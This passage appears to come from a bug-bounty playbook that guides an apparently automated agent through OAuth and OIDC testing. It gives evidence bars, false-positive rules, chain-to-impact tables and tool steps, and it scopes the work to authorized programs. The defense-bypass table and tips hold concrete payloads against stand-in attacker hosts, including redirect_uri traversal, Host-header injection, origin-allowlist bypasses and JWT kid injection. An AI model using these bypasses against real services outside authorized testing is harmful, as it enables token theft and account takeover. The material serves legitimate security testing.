4. Leakage or confusion: the request that carried the credential out, the claims (`iss`, `aud`,
   purpose) next to the endpoint that accepted the token, plus a rejected control.
5. Sender constraint: the valid binding working and the negative proof or certificate failing, both
   signed by keys you own.
6. Scope: granted scope next to the operation that exceeded it, with the scope check the API skipped.
7. The exact bypass condition when a defense exists; the postcondition at each hop when chained.

## False positives

- Strict full-string redirect rejection is not a finding; a reflected parameter the AS never
  redirects to is not code theft.
- State random, server-side, session-bound, not read from the query, and timing-safe closes CSRF;
  missing SameSite alone is not a finding.
- PKCE with S256 only is a defense; not requiring it for a confidential client is a hardening note.
- A leak needs a receiver: a same-origin-only callback under a strict Referrer-Policy does not leak,
  and a token in a URL you requested is not a log leak.
- An ID token rejected by the resource server, or a foreign token rejected on issuer, is not confusion.
- A missing DPoP implementation is not a vulnerability when sender constraint is not advertised.
- Receiving a requested scope is not escalation; the claim is scope beyond approval or an API acting
  without a scope check.
- A public client with no secret is by design; a secret in a bundle counts when it authenticates.

## Chain to impact

| Base finding | Chain with | Impact |
| --- | --- | --- |
| Open redirect on the client domain | implicit grant `response_type=token` | token theft leads to account takeover |
| XSS in a canvas or iframe app | postMessage handler that receives tokens or storage | first-party token theft, account takeover |
| OAuth code in a URL | analytics or third-party script on the landing page | code exfiltration through the Referer |
| Login CSRF | SSO path traversal plus wildcard postMessage targetOrigin | cross-platform account takeover |
| Low-privilege token with broader scopes | any XSS on a same-site subdomain | silent token capture and takeover |
| Parent-domain cookie from a subdomain | OAuth state or session precedence hijack | account takeover or login CSRF |
| Overprivileged scope | any read or write API behind that scope | data access beyond the consent screen |

## Evidence bar

- The full flow in order, with anonymous and owner-role variants on the same endpoint.
- The destination that received the credential (attacker host, Referer target, collector log) and the
  exchange or replay that turned it into access.
- Claims decoded next to the policy the resource server was expected to enforce, plus a rejected
  control.
- Scope granted next to the operation that exceeded it.
- For CSRF and linking: two principals, the victim-completed flow, and the postcondition.
- The exact bypass condition when a defense exists; truncate or hash live tokens, codes and secrets.

Rejected: reflection only, a token with no protected call, your own account mutation, an untested ID
token, an assumed DPoP implementation, UI-only screenshots, and browser delivery you did not perform.

## Platform execution path

1. `chain-building` with `vulnclass="oauth"` before the first request for the class skeleton and
   proof bar; `family="protocols"` or `text` when the name does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm host and class are in
   scope and payable; `action="detail"` when policy bounds account, SSO or OAuth testing.
3. `obsidra_test_account`: `action="plan"` with `host` and `signup_url`; `action="register"` with
   `max_accounts=2` and `role` for the two principals a linking or CSRF claim needs; `action="list"`
   for ids; `action="lease"` with `owner`; `action="email_check"` with `subject_contains`,
   `link_regex` or `otp_regex`; `action="delete"` at the end.
4. `traffic_search` with `host` and `contains` (`authorize`, `callback`, `token`, `redirect_uri`,
   `code=`), `body_contains` (`access_token`, `id_token`, `state`), `limit` at most 10 and `page`;
   `traffic_get` with `id`; `traffic_blob` with `hash` for a truncated redirect chain.
5. `browser_session` with `action="open"` then `action="navigate"` and `lease_id`;
   `action="audit_identity"` and `action="checkpoint"` around a login; `action="screenshot"`;
   `action="har"` for a popup, Referer or postMessage flow, because the asset gate will not load an
   off-scope attacker origin.
6. `oob_create` with a purpose naming the collector and a short `ttl_minutes` for the postMessage or
   Referer receiver; embed its URL as the attacker origin, then `oob_hits` for the callback.
7. `record_fact` once per verdict: `summary`, `detail` (flow step, claims, header policy),
   `evidence` one line, `confidence` `observed` or `inferred`.
8. `report_finding` with `vulnclass="oauth"`, `name` (class plus endpoint, at most 96 characters),
   `severity`, `summary`, `evidence`, `description`, `impact`, `remediation`, `asset_ids`;
   `insert_assets` with one `endpoint` per surface when the flow has several.
9. `bind_finding_traffic` with `finding_id` and `traffic_refs` roles `baseline`, `proof`,
   `verification` and `supporting`; then `get_finding_traffic` and `update_finding_report` with the
   version read. `honeypot_check` before a login or consent loop; `list_findings` before filing a
   second report on the same flow.

## Defense-bypass pairs

| Defense | Bypass and evidence |
| --- | --- |
| `endsWith()` origin allowlist | put the allowed host in the path: `https://attacker.test/allowed.example` |
| URL host allowlist on a `file=` parameter | fragment confusion plus double encoding: `host.example/attacker.example#.allowed.example` |
| Email verification interstitial | replay the POST to `/oauth/authorize` directly; the server skips the check |
| PKCE on mobile | the app never sends `code_challenge`; strip `code_verifier` from the token request |
| `state` CSRF token | a service worker intercepts the callback URL before state validation |
| redirect_uri prefix match | path traversal: `/callback/../../../../attacker-page` normalizes in the browser |
| postMessage targetOrigin | derive targetOrigin from an attacker-controlled field inside the `state` JSON |
| Android app identity by key hash | sign the malicious app with the public React Native debug keystore |
| Consent screen trust | reuse a legitimate client_id from an IDE plugin; the victim sees real branding |
| Host-header callback URL | inject `attacker.test/legit.example` in the Host header through a proxy |

## Corpus basis

| Id | What it establishes here |
| --- | --- |
| `vendor-010` | The provider issued a valid credential while the relying party's handling diverged: response_type flipped, the deny branch still ran token logic, a Referer open redirect leaked the code. Basis of O2, O3, O8. |
| `vendor-011` | A subdomain set a parent-domain cookie with a narrower path and won precedence for state or session; SameSite does not help because siblings are same-site. Basis of O4, O17. |
| `synack-001` | Consent was a cross-site POST with an unvalidated parameter named `canary`, plus a prerequisite cookie set before consent; forced consent with mail scopes became mailbox access. Basis of O4. |
| `synack-017` | The refresh endpoint trusted a body username and did not require the old token; an SSO redirect leaked page content beside the 302; validation checked only the signature. Basis of O7, O11, O14. |
| `synack-019` | Five cheap account-takeover entry points, including a reset token returned in the response and a registration flow that accepted the support address from the footer. Basis of O16. |
| `given-014` | A retired page posted all of localStorage to `window.opener` with targetOrigin `*` on load, with no credential and no interaction. Basis of O8. |
| `given-016` | The token lived in localStorage and the wildcard postMessage dumped it; replay wrote the keys on the target origin and opened the admin console. Basis of O8. |
| `synack-048` | Origin checks absent, implemented as a substring `includes`, or compared against `window.origin` (null in a sandbox) were bypassable. Basis of O8. |
| `synack-063` | A dangling CNAME handed over a subdomain whose script set a parent-domain cookie for the whole domain. Basis of O4, O17. |
| `vendor-009` | A path-prefix cache rule plus a CDN that did not normalize `%2F..%2F` stored an authenticated API response holding the session token. Basis of O8. |

## Pro tips

1. Start with `.well-known/openid-configuration`; it maps flows, scopes, PKCE methods, auth methods,
   registration and keys.
2. Test redirect_uri with open redirects on the client domain; it is the most commonly exploitable
   vector and composes with implicit grant.
3. `kid` is an underrated injection point: test path traversal, SQL and command contexts.
4. A server accepting both RS256 and HS256 is the precondition for key confusion; confirm which
   algorithm the verifier picks from the token.
5. Implicit flow tokens in fragments leak through the Referer when the page loads external content.
6. Account linking CSRF is high impact and under-tested; the postcondition is attacker login.
7. Test refresh rotation concurrently; a rotation that does not invalidate the old token persists
   access.
10. Decode base64 in tokens and state parameters; both carry exploitable structure.
11. When `state` is structured JSON, every field is an attack surface; trace each to a decision.
13. Enumerate every client_id the product uses: mobile, IDE, CLI and internal tools have weaker PKCE
    enforcement and localhost redirects.
14. Chain low-severity open redirects with implicit grants; the combination is underrated by triage.
15. For every granted scope enumerate the API endpoints it unlocks; consent screens omit capability.

## Summary

OAuth and OIDC findings live where one party validated the wrong property before a credential was
issued or accepted. The catalog tests delivery first, then the credential's binding to the request,
then what the token proves, then the identity graph. `oauth` owns the flow model and class-level
tree; this file supplies the variants, payloads and proofs.
